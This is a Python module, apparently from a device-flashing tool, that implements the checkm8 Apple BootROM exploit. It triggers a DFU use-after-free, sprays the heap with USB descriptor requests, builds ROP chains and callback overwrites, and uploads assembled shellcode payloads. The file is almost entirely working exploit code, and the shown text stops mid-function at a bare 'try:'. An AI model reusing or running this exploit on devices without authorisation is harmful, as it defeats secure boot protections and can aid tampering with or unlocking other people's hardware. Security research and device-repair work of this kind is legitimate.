"""Native checkm8 BootROM DFU exploit (ported from tr4mpass/gaster flow).

The exploit runs against an Apple DFU device (VID 0x05AC / PID 0x1227) using
PyUSB for the synchronous control requests and the already-loaded libusb
shared library for the asynchronous DFU_DNLOAD cancel that triggers the
BootROM use-after-free.

Four stages mirror the reference implementation:

1. ``reset``  - bring the DFU state machine back to ``dfuIDLE``.
2. ``setup``  - async ``DFU_DNLOAD`` + abort so the freed io_buffer pointer
   stays live (UAF), confirmed by a STALL on the padding request.
3. ``spray``  - heap grooming with ``GET_DESCRIPTOR`` stall/leak/no-leak
   requests (chip specific hole/large-leak configuration).
4. ``patch``  - overwrite the freed callback with ``insecure_memory_base``
   (or the ROP chain on TLBI-equipped SoCs), upload the assembled payload
   and finalize with a USB bus reset.
"""
from __future__ import annotations

import ctypes
import struct
import time
from collections.abc import Callable
from dataclasses import dataclass
from typing import Any

from turboflash.device import apple_usb
from turboflash.device.apple_chip_db import ChipInfo, chip_lookup, is_armv7_cpid, uses_payload_a9
from turboflash.device.apple_payloads import (
    GASTER_PWND_TAG,
    PAYLOAD_A9,
    PAYLOAD_HANDLE_CHECKM8_REQUEST,
    PAYLOAD_HANDLE_CHECKM8_REQUEST_ARMV7,
    PAYLOAD_NOTA9,
    PAYLOAD_NOTA9_ARMV7,
)
from turboflash.device.apple_usb import AppleUsbError

CHECKM8_CPIDS = {"0x8960", "0x7000", "0x7001", "0x7002", "0x8000", "0x8003",
                 "0x8010", "0x8011", "0x8012", "0x8015"}

# Magic values shared with the gaster/tr4mpass payload headers.
EXEC_MAGIC = 0x6578656365786563
MEMC_MAGIC = 0x6D656D636D656D63
DONE_MAGIC = 0x646F6E65646F6E65

DFU_FILE_SUFFIX_LEN = 16
DFU_MAX_TRANSFER_SZ = 0x800
EP0_MAX_PACKET_SZ = 0x40
ARM_16K_TT_L2_SZ = 0x2000000
MAX_BLOCK_SZ = 0x50

MAX_EXPLOIT_TRIES = 3
MAX_SETUP_RETRIES = 50
MAX_STALL_RETRIES = 100
MAX_LEAK_RETRIES = 100

STALL_TIMEOUT_MS = 1
USB_TIMEOUT_MS = 5000
USB_ABORT_TIMEOUT_DEFAULT = 5
USB_ABORT_TIMEOUT_MIN = 0
USB_DNLOAD_ABORT_TOTAL_MS = 200
DFU_RESET_RETRY_DELAY_SEC = 0.02
DFU_POST_CLRSTATUS_DELAY_SEC = 0.05

# libusb error codes (negative).
LIBUSB_ERROR_IO = -1
LIBUSB_ERROR_TIMEOUT = -7
LIBUSB_ERROR_PIPE = -9

# DFU requests / states.
DFU_REQ_DNLOAD = 1
DFU_REQ_CLRSTATUS = 4
DFU_REQ_ABORT = 6
DFU_BMRT_OUT = 0x21
DFU_BMRT_IN = 0xA1
DFU_STATE_IDLE = 2
DFU_STATE_MANIFEST_WAIT_RESET = 8
DFU_STATE_ERROR = 10

USB_MAX_STRING_DESC_IDX = 10

# Payload tail sizes (ctypes sizeof() of the C structures).
PAYLOAD_A9_TAIL = 16 + 11 * 8          # pwnd[16] + 11 uint64_t
PAYLOAD_NOTA9_TAIL = 16 + 10 * 8       # pwnd[16] + 10 uint64_t
PAYLOAD_ARMV7_TAIL = 16 + 9 * 4        # pwnd[16] + 9 uint32_t
HANDLER_TAIL = 7 * 8                   # 7 uint64_t
HANDLER_ARMV7_TAIL = 7 * 4             # 7 uint32_t
DFU_CALLBACK_CALLBACK_OFFSET = 0x20


class Checkm8Error(AppleUsbError):
    pass


@dataclass
class DfuStatus:
    b_status: int
    poll_timeout_ms: int
    b_state: int
    i_string: int


LogCallback = Callable[[str], None]


def _noop_log(_message: str) -> None:
    pass


def _usb_error_code(exc: BaseException) -> int:
    code = getattr(exc, "backend_code", None)
    if isinstance(code, int):
        return code
    errno_value = getattr(exc, "errno", None)
    if isinstance(errno_value, int) and errno_value < 0:
        return errno_value
    return LIBUSB_ERROR_IO


def _write_u32(buf: bytearray, offset: int, value: int) -> None:
    struct.pack_into("<I", buf, offset, value & 0xFFFFFFFF)


def _write_u64(buf: bytearray, offset: int, value: int) -> None:
    struct.pack_into("<Q", buf, offset, value & 0xFFFFFFFFFFFFFFFF)


def _pad_pwnd() -> bytes:
    tag = GASTER_PWND_TAG.encode("ascii")[:15]
    return tag + b"\x00" * (16 - len(tag))


# ---------------------------------------------------------------------------
# USB transport wrappers
# ---------------------------------------------------------------------------

class PyUsbDfuTransport:
    """Control-transfer adapter over an opened PyUSB Apple DFU device."""

    def __init__(self, dev: Any):
        self.dev = dev

    @property
    def _raw_handle(self) -> Any:
        ctx = getattr(self.dev, "_ctx", None)
        handle = getattr(ctx, "handle", None)
        if handle is None:
            raise Checkm8Error("PyUSB device has no raw libusb handle for async transfer.")
        return handle

    @property
    def _libusb_context(self) -> Any:
        import usb.backend.libusb1 as libusb1

        backend = libusb1.get_backend()
        if backend is None:
            raise Checkm8Error("PyUSB libusb backend is not available.")
        return backend.ctx

    def control_transfer(self, bm: int, req: int, value: int, index: int,
                         data: bytes | None, length: int, timeout_ms: int) -> tuple[int, bytes]:
        """Run one control transfer and return ``(libusb-style code, IN data)``."""
        effective_timeout = max(1, int(timeout_ms))
        try:
            if bm & 0x80:
                result = self.dev.ctrl_transfer(bm, req, value, index, int(length), effective_timeout)
                payload = bytes(result) if result is not None else b""
                return len(payload), payload
            payload = bytes(data or b"")[:length]
            written = self.dev.ctrl_transfer(bm, req, value, index, payload, effective_timeout)
            return int(written) if written is not None else len(payload), b""
        except Exception as exc:  # usb.core.USBError / USBTimeoutError
            code = _usb_error_code(exc)
            if code >= 0:
                code = LIBUSB_ERROR_IO
            return code, b""

    def dnload_abort(self, bm: int, req: int, value: int, index: int,
                     data: bytes, length: int, abort_ms: int) -> int:
        """Submit an async control OUT, wait *abort_ms*, then cancel it.

        Mirrors ``usb_ctrl_transfer_dnload_abort`` from tr4mpass (gaster's
        abort-based UAF setup). Falls back to a synchronous short-timeout
        transfer when the libusb async symbols/handle are unavailable.
        """
        try:
            return self._dnload_abort_libusb(bm, req, value, index, data, length, abort_ms)
        except Exception:
            return self._dnload_abort_sync(bm, req, value, index, data, length, abort_ms)

    def _dnload_abort_sync(self, bm: int, req: int, value: int, index: int,
                           data: bytes, length: int, abort_ms: int) -> int:
        code, _ = self.control_transfer(bm, req, value, index, data, length, abort_ms)
        if code in (LIBUSB_ERROR_TIMEOUT, LIBUSB_ERROR_PIPE):
            return 0
        return -1 if code < 0 else code

    def _dnload_abort_libusb(self, bm: int, req: int, value: int, index: int,
                             data: bytes, length: int, abort_ms: int) -> int:
        import usb.backend.libusb1 as libusb1

        lib = libusb1._lib
        if lib is None:
            raise Checkm8Error("PyUSB libusb library is not loaded.")
        # Prototypes not installed by PyUSB.
        lib.libusb_cancel_transfer.argtypes = [libusb1._libusb_transfer_p]
        lib.libusb_cancel_transfer.restype = ctypes.c_int

        class _Timeval(ctypes.Structure):
            _fields_ = [("tv_sec", ctypes.c_long), ("tv_usec", ctypes.c_long)]

        lib.libusb_handle_events_timeout_completed.argtypes = [
            ctypes.c_void_p, ctypes.POINTER(_Timeval), ctypes.POINTER(ctypes.c_int)]
        lib.libusb_handle_events_timeout_completed.restype = ctypes.c_int

        handle = self._raw_handle
        context = self._libusb_context
        transfer_p = lib.libusb_alloc_transfer(0)
        if not transfer_p:
            raise Checkm8Error("libusb_alloc_transfer failed.")
        transfer = transfer_p.contents
        try:
            setup = struct.pack("<BBHHH", bm, req, value & 0xFFFF, index & 0xFFFF, length & 0xFFFF)
            payload = bytes(data or b"")[:length]
            raw_buffer = ctypes.create_string_buffer(setup + payload, 8 + max(length, len(payload)))
            state = {"done": False}

            def _completion_cb(_transfer_ptr: Any) -> None:
                state["done"] = True

            callback = libusb1._libusb_transfer_cb_fn_p(_completion_cb)
            transfer.dev_handle = handle
            transfer.flags = 0
            transfer.endpoint = 0
            transfer.type = 0  # LIBUSB_TRANSFER_TYPE_CONTROL
            transfer.timeout = max(1, int(USB_DNLOAD_ABORT_TOTAL_MS))
            transfer.status = 0
            transfer.length = 8 + length
            transfer.actual_length = 0
            transfer.callback = callback
            transfer.user_data = None
            transfer.buffer = ctypes.cast(raw_buffer, ctypes.c_void_p)
            transfer.num_iso_packets = 0

            submitted = lib.libusb_submit_transfer(transfer_p)
            if submitted != 0:
                return -1

            completed = ctypes.c_int(0)
            # Phase 1: wait abort_ms for a STATUS completion.
            tv = _Timeval(abort_ms // 1000, (abort_ms % 1000) * 1000)
            lib.libusb_handle_events_timeout_completed(
                context, ctypes.byref(tv), ctypes.byref(completed))
            # Phase 2: cancel when still pending.
            if not state["done"]:
                lib.libusb_cancel_transfer(transfer_p)
            # Phase 3: wait for CANCELLED/TIMEOUT/COMPLETED (bounded).
            deadline = time.monotonic() + (USB_DNLOAD_ABORT_TOTAL_MS + 600) / 1000.0
            while not state["done"] and time.monotonic() < deadline:
                tv = _Timeval(0, 50000)
                lib.libusb_handle_events_timeout_completed(
                    context, ctypes.byref(tv), ctypes.byref(completed))
            return int(transfer.actual_length) if state["done"] else 0
        finally:
            lib.libusb_free_transfer(transfer_p)

    def reset_device(self) -> int:
        try:
            self.dev.reset()
            return 0
        except Exception as exc:
            code = _usb_error_code(exc)
            return code if code < 0 else LIBUSB_ERROR_IO


def resolve_transport(device: Any) -> Any:
    """Accept a NativeAppleUsb, a PyUSB device or a transport-like fake."""
    if device is None:
        raise Checkm8Error("No DFU transport/device supplied.")
    if hasattr(device, "dnload_abort") and hasattr(device, "control_transfer"):
        return device
    dev = getattr(device, "dev", None)
    if dev is not None:
        return PyUsbDfuTransport(dev)
    if hasattr(device, "ctrl_transfer"):
        return PyUsbDfuTransport(device)
    raise Checkm8Error(f"Unsupported checkm8 transport/device: {type(device).__name__}")


# ---------------------------------------------------------------------------
# Payload assembly
# ---------------------------------------------------------------------------

def _usb_rop_callbacks(addr: int, chip: ChipInfo, callbacks: list[tuple[int, int]]) -> bytes:
    out = bytearray()
    callback_count = len(callbacks)
    for i in range(0, callback_count, 5):
        block_0 = bytearray()
        block_1 = bytearray()
        for j in range(5):
            addr += MAX_BLOCK_SZ // 5
            if j == 4:
                addr += MAX_BLOCK_SZ
            if i + j < callback_count - 1:
                block_0 += struct.pack("<QQ", chip.func_gadget, addr)
                block_1 += struct.pack("<QQ", callbacks[i + j][1], callbacks[i + j][0])
            elif i + j == callback_count - 1:
                block_0 += struct.pack("<QQ", chip.func_gadget, 0)
                block_1 += struct.pack("<QQ", callbacks[i + j][1], callbacks[i + j][0])
            else:
                block_0 += struct.pack("<QQ", 0, 0)
        out += block_0 + block_1
    return bytes(out)


def _handler_tail_bytes(chip: ChipInfo) -> bytes:
    return struct.pack(
        "<7Q",
        chip.handle_interface_request,
        chip.insecure_memory_base,
        EXEC_MAGIC,
        DONE_MAGIC,
        MEMC_MAGIC,
        chip.memcpy_addr,
        chip.usb_core_do_transfer,
    )


def _handler_tail_armv7_bytes(chip: ChipInfo) -> bytes:
    return struct.pack(
        "<7I",
        chip.handle_interface_request & 0xFFFFFFFF,
        chip.insecure_memory_base & 0xFFFFFFFF,
        EXEC_MAGIC & 0xFFFFFFFF,
        DONE_MAGIC & 0xFFFFFFFF,
        MEMC_MAGIC & 0xFFFFFFFF,
        chip.memcpy_addr & 0xFFFFFFFF,
        chip.usb_core_do_transfer & 0xFFFFFFFF,
    )


def assemble_payload(chip: ChipInfo) -> bytes:
    """Assemble header + shellcode + request-handler payload for *chip*."""
    if is_armv7_cpid(chip.cpid):
        main_blob, main_tail_len = PAYLOAD_NOTA9_ARMV7, PAYLOAD_ARMV7_TAIL
        handler_blob, handler_tail_len = PAYLOAD_HANDLE_CHECKM8_REQUEST_ARMV7, HANDLER_ARMV7_TAIL
    elif uses_payload_a9(chip.cpid):
        main_blob, main_tail_len = PAYLOAD_A9, PAYLOAD_A9_TAIL
        handler_blob, handler_tail_len = PAYLOAD_HANDLE_CHECKM8_REQUEST, HANDLER_TAIL
    else:
        main_blob, main_tail_len = PAYLOAD_NOTA9, PAYLOAD_NOTA9_TAIL
        handler_blob, handler_tail_len = PAYLOAD_HANDLE_CHECKM8_REQUEST, HANDLER_TAIL

    if len(main_blob) <= main_tail_len or len(handler_blob) <= handler_tail_len:
        raise Checkm8Error("Embedded payload blobs are truncated.")
    main_code = main_blob[: len(main_blob) - main_tail_len]
    handler_code = handler_blob[: len(handler_blob) - handler_tail_len]
    main_code_len = len(main_code)
    handler_code_len = len(handler_code)

    alloc_len = main_code_len + main_tail_len + handler_code_len + handler_tail_len
    if chip.tlbi:
        alloc_len += DFU_MAX_TRANSFER_SZ
    buf = bytearray(alloc_len)
    offset = 0

    if chip.tlbi:
        callbacks = [
            (chip.write_ttbr0, chip.insecure_memory_base),
            (chip.tlbi, 0),
            (chip.insecure_memory_base + ARM_16K_TT_L2_SZ + chip.ttbr0_sram_off + 2 * 8, 0),
            (chip.write_ttbr0, chip.ttbr0_addr),
            (chip.tlbi, 0),
            (chip.ret_gadget, 0),
        ]
        _write_u64(buf, chip.ttbr0_vrom_off, 0x1000006A5)
        _write_u64(buf, chip.ttbr0_vrom_off + 8, 0x60000100000625)
        _write_u64(buf, chip.ttbr0_sram_off, 0x60000180000625)
        _write_u64(buf, chip.ttbr0_sram_off + 8, 0x1800006A5)
        rop = _usb_rop_callbacks(chip.insecure_memory_base, chip, callbacks)
        rop_start = DFU_CALLBACK_CALLBACK_OFFSET
        buf[rop_start:rop_start + len(rop)] = rop
        offset = chip.ttbr0_sram_off + 2 * 8

    buf[offset:offset + main_code_len] = main_code
    offset += main_code_len

    if is_armv7_cpid(chip.cpid):
        main_tail = (
            _pad_pwnd()
            + struct.pack(
                "<9I",
                chip.payload_dest_armv7 & 0xFFFFFFFF,
                chip.dfu_handle_bus_reset & 0xFFFFFFFF,
                chip.dfu_handle_request & 0xFFFFFFFF,
                (main_code_len + PAYLOAD_ARMV7_TAIL) & 0xFFFFFFFF,
                (handler_code_len + HANDLER_ARMV7_TAIL) & 0xFFFFFFFF,
                chip.memcpy_addr & 0xFFFFFFFF,
                chip.gUSBSerialNumber & 0xFFFFFFFF,
                chip.usb_create_string_descriptor & 0xFFFFFFFF,
                chip.usb_serial_number_string_descriptor & 0xFFFFFFFF,
            )
        )
        buf[offset:offset + len(main_tail)] = main_tail
        offset += len(main_tail)
        buf[offset:offset + handler_code_len] = handler_code
        offset += handler_code_len
        handler_tail = _handler_tail_armv7_bytes(chip)
        buf[offset:offset + len(handler_tail)] = handler_tail
        offset += len(handler_tail)
        return bytes(buf[:offset])

    payload_dest = (chip.boot_tramp_end - handler_code_len - handler_tail_len)
    patch_addr = chip.patch_addr
    if chip.tlbi:
        patch_addr += ARM_16K_TT_L2_SZ
    if uses_payload_a9(chip.cpid):
        main_tail = (
            _pad_pwnd()
            + struct.pack(
                "<11Q",
                payload_dest,
                chip.dfu_handle_bus_reset,
                chip.dfu_handle_request,
                main_code_len + PAYLOAD_A9_TAIL,
                handler_code_len + HANDLER_TAIL,
                chip.memcpy_addr,
                chip.gUSBSerialNumber,
                chip.usb_create_string_descriptor,
                chip.usb_serial_number_string_descriptor,
                chip.ttbr0_addr + chip.ttbr0_vrom_off,
                patch_addr,
            )
        )
    else:
        main_tail = (
            _pad_pwnd()
            + struct.pack(
                "<10Q",
                payload_dest,
                chip.dfu_handle_bus_reset,
                chip.dfu_handle_request,
                main_code_len + PAYLOAD_NOTA9_TAIL,
                handler_code_len + HANDLER_TAIL,
                chip.memcpy_addr,
                chip.gUSBSerialNumber,
                chip.usb_create_string_descriptor,
                chip.usb_serial_number_string_descriptor,
                patch_addr,
            )
        )
    buf[offset:offset + len(main_tail)] = main_tail
    offset += len(main_tail)
    buf[offset:offset + handler_code_len] = handler_code
    offset += handler_code_len
    handler_tail = _handler_tail_bytes(chip)
    buf[offset:offset + len(handler_tail)] = handler_tail
    offset += len(handler_tail)
    return bytes(buf[:offset])


# ---------------------------------------------------------------------------
# Low-level DFU requests
# ---------------------------------------------------------------------------

def _ctrl(transport: Any, bm: int, req: int, value: int, index: int,
          data: bytes | None, length: int, timeout_ms: int) -> tuple[int, bytes]:
    code, payload = transport.control_transfer(bm, req, value, index, data, length, timeout_ms)
    return int(code), payload


def _raw_async_ret(transport: Any, bm: int, req: int, value: int, index: int,
                   buf_len: int, timeout_ms: int) -> int:
    """Mirror usb_ctrl_transfer_async_ret: TIMEOUT/PIPE normalize to 0."""
    code, _payload = _ctrl(transport, bm, req, value, index, None, buf_len, timeout_ms)
    if code < 0:
        if code in (LIBUSB_ERROR_TIMEOUT, LIBUSB_ERROR_PIPE):
            return 0
        return -1
    return code


def dfu_get_status(transport: Any) -> DfuStatus | None:
    code, data = _ctrl(transport, DFU_BMRT_IN, 0x03, 0, 0, None, 6, USB_TIMEOUT_MS)
    if code != 6 or len(data) != 6:
        return None
    return DfuStatus(
        b_status=data[0],
        poll_timeout_ms=data[1] | (data[2] << 8) | (data[3] << 16),
        b_state=data[4],
        i_string=data[5],
    )


def _dfu_clr_status(transport: Any) -> int:
    code, _ = _ctrl(transport, DFU_BMRT_OUT, DFU_REQ_CLRSTATUS, 0, 0, b"", 0, USB_TIMEOUT_MS)
    return code


def _dfu_abort(transport: Any) -> int:
    code, _ = _ctrl(transport, DFU_BMRT_OUT, DFU_REQ_ABORT, 0, 0, b"", 0, USB_TIMEOUT_MS)
    return code


def dfu_reset_to_idle(transport: Any, *, log: LogCallback = _noop_log,
                      sleep: Callable[[float], None] = time.sleep) -> bool:
    """Bring the DFU state machine back to dfuIDLE (H8-style retry loop)."""
    saw_status = False
    consecutive_failures = 0
    for _attempt in range(10):
        status = dfu_get_status(transport)
        if status is None:
            consecutive_failures += 1
            sleep(DFU_RESET_RETRY_DELAY_SEC)
            continue
        saw_status = True
        consecutive_failures = 0
        if status.b_state == DFU_STATE_IDLE and status.b_status == 0:
            return True
        if status.b_state == DFU_STATE_ERROR:
            _dfu_clr_status(transport)
            sleep(DFU_RESET_RETRY_DELAY_SEC)
            continue
        if status.b_state == DFU_STATE_MANIFEST_WAIT_RESET:
            _dfu_clr_status(transport)
            _dfu_abort(transport)
            sleep(DFU_RESET_RETRY_DELAY_SEC)
            continue
        _dfu_abort(transport)
        sleep(DFU_RESET_RETRY_DELAY_SEC)
    if not saw_status and consecutive_failures >= 10:
        log("dfu_reset_to_idle: GETSTATUS timed out on every attempt; assuming fresh DFU state is idle")
        return True
    status = dfu_get_status(transport)
    return bool(status and status.b_state == DFU_STATE_IDLE)


# ---------------------------------------------------------------------------
# Exploit stages
# ---------------------------------------------------------------------------

def checkm8_stage_reset(transport: Any, *, log: LogCallback = _noop_log,
                        sleep: Callable[[float], None] = time.sleep) -> bool:
    log("checkm8: stage 1/4 -- reset DFU state")
    status = dfu_get_status(transport)
    if status is not None:
        log(f"checkm8_stage_reset: device state=0x{status.b_state:02X} status=0x{status.b_status:02X}")
    if not dfu_reset_to_idle(transport, log=log, sleep=sleep):
        log("checkm8_stage_reset: failed to reach dfuIDLE")
        return False
    log("checkm8: stage 1 complete -- DFU state reset to idle")
    return True


def checkm8_stage_setup(transport: Any, chip: ChipInfo, *, log: LogCallback = _noop_log,
                        sleep: Callable[[float], None] = time.sleep) -> bool:
    overwrite_pad = chip.config_overwrite_pad
    usb_timeout = USB_ABORT_TIMEOUT_DEFAULT
    usb_abort_timeout = usb_timeout - 1
    log(f"checkm8: stage 2/4 -- setup (overwrite_pad=0x{overwrite_pad:X})")
    if overwrite_pad <= 0:
        log("checkm8_stage_setup: chip has no overwrite pad configured")
        return False

    for attempt in range(1, MAX_SETUP_RETRIES + 1):
        dnload = b"\x00" * DFU_MAX_TRANSFER_SZ
        sent = transport.dnload_abort(DFU_BMRT_OUT, DFU_REQ_DNLOAD, 0, 0,
                                      dnload, DFU_MAX_TRANSFER_SZ, usb_abort_timeout)
        if sent >= 0 and sent < overwrite_pad:
            pad_len = overwrite_pad - sent
            pad_ret, _ = _ctrl(transport, 0x00, 0x00, 0, 0, b"\x00" * pad_len, pad_len, USB_TIMEOUT_MS)
            if pad_ret == LIBUSB_ERROR_PIPE:
                log(f"checkm8: stage 2 complete -- UAF triggered (sent={sent}, pad={pad_len}, "
                    f"attempt={attempt})")
                return True
        # Recovery DNLOAD for the next attempt.
        _ctrl(transport, DFU_BMRT_OUT, DFU_REQ_DNLOAD, 0, 0,
              b"\x00" * EP0_MAX_PACKET_SZ, EP0_MAX_PACKET_SZ, USB_TIMEOUT_MS)
        usb_abort_timeout = ((usb_abort_timeout + 1)
                             % (usb_timeout - USB_ABORT_TIMEOUT_MIN + 1)
                             + USB_ABORT_TIMEOUT_MIN)
        sleep(0.001)
    log(f"checkm8_stage_setup: exceeded {MAX_SETUP_RETRIES} retries, giving up")
    return False


def checkm8_usb_request_stall(transport: Any) -> bool:
    code, _ = _ctrl(transport, 0x02, 0x03, 0, 0x80, None, 0, USB_TIMEOUT_MS)
    return code == LIBUSB_ERROR_PIPE


def checkm8_usb_request_leak(transport: Any, iserial_idx: int) -> bool:
    ret = _raw_async_ret(transport, 0x80, 0x06,
                         (3 << 8) | (iserial_idx & 0xFF), USB_MAX_STRING_DESC_IDX,
                         EP0_MAX_PACKET_SZ, STALL_TIMEOUT_MS)
    return ret == 0


def checkm8_stall(transport: Any, iserial_idx: int, *, max_retries: int = MAX_STALL_RETRIES) -> bool:
    usb_timeout = USB_ABORT_TIMEOUT_DEFAULT
    usb_abort_timeout = usb_timeout - 1
    desc_len = 3 * EP0_MAX_PACKET_SZ
    for _attempt in range(1, max_retries + 1):
        ret = _raw_async_ret(transport, 0x80, 0x06,
                             (3 << 8) | (iserial_idx & 0xFF), USB_MAX_STRING_DESC_IDX,
                             desc_len, usb_abort_timeout)
        if ret >= 0 and ret < desc_len and checkm8_usb_request_leak(transport, iserial_idx):
            return True
        usb_abort_timeout = ((usb_abort_timeout + 1)
                             % (usb_timeout - USB_ABORT_TIMEOUT_MIN + 1)
                             + USB_ABORT_TIMEOUT_MIN)
    return False


def checkm8_no_leak(transport: Any, iserial_idx: int) -> bool:
    ret = _raw_async_ret(transport, 0x80, 0x06,
                         (3 << 8) | (iserial_idx & 0xFF), USB_MAX_STRING_DESC_IDX,
                         3 * EP0_MAX_PACKET_SZ + 1, STALL_TIMEOUT_MS)
    return ret == 0


def checkm8_stage_spray(transport: Any, chip: ChipInfo, iserial_idx: int, *,
                        skip_clrstatus: bool = False,
                        log: LogCallback = _noop_log,
                        sleep: Callable[[float], None] = time.sleep) -> bool:
    log(f"checkm8: stage 3/4 -- heap spray (iSerial idx {iserial_idx})")
    if chip.config_large_leak == 0:
        if chip.cpid in (0x7001, 0x7000, 0x7002, 0x8003, 0x8000):
            attempts = 0
            while not (checkm8_usb_request_stall(transport)
                       and checkm8_usb_request_leak(transport, iserial_idx)
                       and checkm8_no_leak(transport, iserial_idx)):
                attempts += 1
                if attempts > MAX_STALL_RETRIES:
                    log(f"checkm8_stage_spray: path A exceeded {MAX_STALL_RETRIES} retries")
                    return False
        else:
            if not checkm8_stall(transport, iserial_idx):
                log("checkm8_stall failed")
                return False
            for index in range(chip.config_hole):
                hole_attempt = 0
                while not checkm8_no_leak(transport, iserial_idx):
                    hole_attempt += 1
                    if hole_attempt > MAX_STALL_RETRIES:
                        log(f"checkm8_stage_spray: no_leak hole {index} exceeded retries")
                        return False
            final_attempt = 0
            while not (checkm8_usb_request_leak(transport, iserial_idx)
                       and checkm8_no_leak(transport, iserial_idx)):
                final_attempt += 1
                if final_attempt > MAX_STALL_RETRIES:
                    log("checkm8_stage_spray: path B final loop exceeded retries")
                    return False
        if not skip_clrstatus:
            clr_len = 3 * EP0_MAX_PACKET_SZ + 1
            _ctrl(transport, DFU_BMRT_OUT, DFU_REQ_CLRSTATUS, 0, 0,
                  b"\x00" * clr_len, clr_len, USB_TIMEOUT_MS)
        else:
            log("[DFU] stage 3: skip CLR_STATUS (DFU already in dfuIDLE)")
    else:
        for index in range(chip.config_large_leak):
            attempts = 0
            while not checkm8_usb_request_stall(transport):
                attempts += 1
                if attempts > MAX_STALL_RETRIES:
                    log(f"checkm8_stage_spray: large_leak stall {index} exceeded retries")
                    return False
        _dfu_clr_status(transport)
    # Let short-timeout GET_DESCRIPTOR buffers drain before stage 4 (usbipd).
    sleep(1.0)
    log("checkm8: stage 3 complete -- heap spray done")
    return True


def _build_overwrite(chip: ChipInfo) -> bytes:
    if is_armv7_cpid(chip.cpid):
        # dfu_callback_armv7_t: callback is field index 5.
        return struct.pack("<7I", 0, 0, 0, 0, 0, chip.insecure_memory_base & 0xFFFFFFFF, 0)
    if chip.tlbi:
        callback = chip.nop_gadget
        next_ptr = chip.insecure_memory_base + DFU_CALLBACK_CALLBACK_OFFSET
    else:
        callback = chip.insecure_memory_base
        next_ptr = 0
    # dfu_callback_t: u32 endpoint, u32 pad, u64 io_buffer, u32 status, u32 io_len,
    # u32 ret_cnt, u32 pad, u64 callback, u64 next
    return struct.pack("<IIQIIIIQQ", 0, 0, 0, 0, 0, 0, 0, callback, next_ptr)


def _send_overwrite(transport: Any, data: bytes) -> bool:
    code, _ = _ctrl(transport, 0x02, 0x03, 0, 0x80, data, len(data), USB_TIMEOUT_MS)
    if code in (LIBUSB_ERROR_PIPE, LIBUSB_ERROR_TIMEOUT):
        return True
    return False


def _send_payload_chunks(transport: Any, payload: bytes, log: LogCallback) -> bool:
    offset = 0
    while offset < len(payload):
        chunk = payload[offset:offset + DFU_MAX_TRANSFER_SZ]
        code, _ = _ctrl(transport, DFU_BMRT_OUT, DFU_REQ_DNLOAD, 0, 0,
                        chunk, len(chunk), USB_TIMEOUT_MS)
        if code < 0 and code != LIBUSB_ERROR_TIMEOUT:
            log(f"send_payload_chunks: hard error at offset {offset}: {code}")
            return False
        offset += len(chunk)
    return True


def _dfu_getstatus_quick(transport: Any) -> int:
    code, _ = _ctrl(transport, DFU_BMRT_IN, 0x03, 0, 0, None, 6, 200)
    return code


def _send_dfu_finalize(transport: Any, log: LogCallback) -> None:
    _ctrl(transport, DFU_BMRT_OUT, DFU_REQ_DNLOAD, 0, 0,
          b"\x00" * DFU_FILE_SUFFIX_LEN, DFU_FILE_SUFFIX_LEN, USB_TIMEOUT_MS)
    _ctrl(transport, DFU_BMRT_OUT, DFU_REQ_DNLOAD, 0, 0, b"", 0, USB_TIMEOUT_MS)
    for _ in range(3):
        _dfu_getstatus_quick(transport)
    log("send_dfu_finalize: USB bus reset (libusb_reset_device)...")
    transport.reset_device()


def checkm8_stage_patch(transport: Any, chip: ChipInfo, iserial_idx: int, *,
                        log: LogCallback = _noop_log,
                        sleep: Callable[[float], None] = time.sleep) -> bool:
    log("checkm8: stage 4/4 -- overwrite with payload")
    payload = assemble_payload(chip)
    if chip.tlbi:
        if not (checkm8_usb_request_stall(transport)
                and checkm8_usb_request_leak(transport, iserial_idx)):
            log("checkm8_stage_patch: pre-overwrite stall/leak failed")
            return False
    if not _send_overwrite(transport, _build_overwrite(chip)):
        log("checkm8_stage_patch: overwrite did not STALL")
        return False
    if not _send_payload_chunks(transport, payload, log):
        return False
    _send_dfu_finalize(transport, log)
    sleep(0.1)
    log("checkm8: stage 4 complete -- payload delivered, finalize sent")
    return True


# ---------------------------------------------------------------------------
# Public API
# ---------------------------------------------------------------------------

def supports_checkm8(cpid: str | int) -> bool:
    chip = _chip_from_value(cpid)
    if chip is not None:
        return bool(chip.checkm8_vulnerable)
    if isinstance(cpid, str):
        return cpid.strip().lower() in CHECKM8_CPIDS
    return False


def _chip_from_value(value: str | int | ChipInfo | None) -> ChipInfo | None:
    if value is None:
        return None
    if isinstance(value, ChipInfo):
        return value
    if isinstance(value, str):
        text = value.strip()
        if not text:
            return None
        try:
            return chip_lookup(int(text, 16))
        except ValueError:
            return None
    try:
        return chip_lookup(int(value))
    except (TypeError, ValueError):
        return None


def _resolve_chip(device: Any, cpid: str | int | ChipInfo | None) -> ChipInfo:
    chip = _chip_from_value(cpid)
    if chip is not None:
        return chip
    info = getattr(device, "info", None)
    if isinstance(info, dict):
        chip = _chip_from_value(info.get("CPID"))
        if chip is not None:
            return chip
    serial = getattr(device, "serial", "") or getattr(device, "serial_number", "") or ""
    if serial:
        parsed = apple_usb.parse_recovery_serial(str(serial), apple_usb.MODE_DFU)
        chip = _chip_from_value(parsed.get("CPID"))
        if chip is not None:
            return chip
    raise Checkm8Error("checkm8 requires a known CPID (pass cpid=... for fake/offline transports).")


def _resolve_iserial(device: Any, transport: Any, iserial_idx: int | None) -> int:
    if iserial_idx:
        return int(iserial_idx) & 0xFF
    for target in (getattr(transport, "dev", None), device):
        raw = getattr(target, "iSerialNumber", None)
        if isinstance(raw, int) and raw > 0:
            return raw
    return 3


def checkm8_pwn(device: Any, progress_cb: LogCallback | None = None, *,
                cpid: str | int | ChipInfo | None = None,
                iserial_idx: int | None = None,
                sleep: Callable[[float], None] = time.sleep) -> bool:
    """Run the checkm8 reset/setup/spray/patch stages.

    *device* may be a :class:`NativeAppleUsb`, a PyUSB device, or a
    transport object implementing ``control_transfer``, ``dnload_abort`` and
    ``reset_device`` (used by offline unit tests). Returns True when all
    stages completed; the caller still verifies the PWND marker afterwards.
    """
    log = progress_cb or _noop_log
    transport = resolve_transport(device)
    chip = _resolve_chip(device, cpid)
    if not chip.checkm8_vulnerable:
        raise AppleUsbError(
            f"CPID 0x{chip.cpid:04X} ({chip.name}) is not checkm8-vulnerable "
            "(A12+ uses the identity/session path instead).")
    if chip.insecure_memory_base == 0 or chip.config_overwrite_pad == 0:
        raise AppleUsbError(
            f"CPID 0x{chip.cpid:04X} ({chip.name}) has no checkm8 exploit offsets in the chip table.")
    serial_index = _resolve_iserial(device, transport, iserial_idx)
    log(f"checkm8_pwn: target {chip.name} CPID 0x{chip.cpid:04X} (iSerial idx {serial_index})")
    try:
